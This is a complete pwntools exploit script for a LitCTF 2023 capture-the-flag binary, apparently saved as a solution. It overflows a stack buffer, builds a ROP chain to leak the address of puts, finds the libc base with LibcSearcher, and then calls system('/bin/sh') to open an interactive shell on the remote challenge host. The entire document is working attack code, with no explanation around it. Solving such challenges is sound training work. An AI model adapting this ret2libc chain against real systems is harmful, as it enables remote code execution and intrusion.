from pwn import *
from LibcSearcher import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '20606')
path = r'E:\ctf\pwn\[LitCTF 2023]狠狠的溢出涅~\附件'
elf = ELF(path + "\\pwn4")
libc_ = ELF(path + "\\libc-2.31.so")

pop_rdi = 0x4007d3
ret_ = 0x400556
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_ = 0x4006B0

payload = flat(b'\x00', b'a' * (0x60 + 0x8 - 0x1), p64(pop_rdi), p64(puts_got), p64(puts_plt) + p64(main_))
p.sendline(payload)
p.recvuntil(b'Leave your message:\n')

puts_libc = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
print(hex(puts_libc))

# 找版本
libc = LibcSearcher('puts', puts_libc) # libc-2.31.so
libc_base = puts_libc - libc.dump('puts')
system_libc = libc_base + libc.dump('system')
bin_sh_libc = libc_base + libc.dump('str_bin_sh')

payload2 = flat(b'\x00', b'a' * (0x60 + 0x8 - 0x1), p64(ret_), p64(pop_rdi), p64(bin_sh_libc) + p64(system_libc))
p.sendline(payload2)
p.interactive()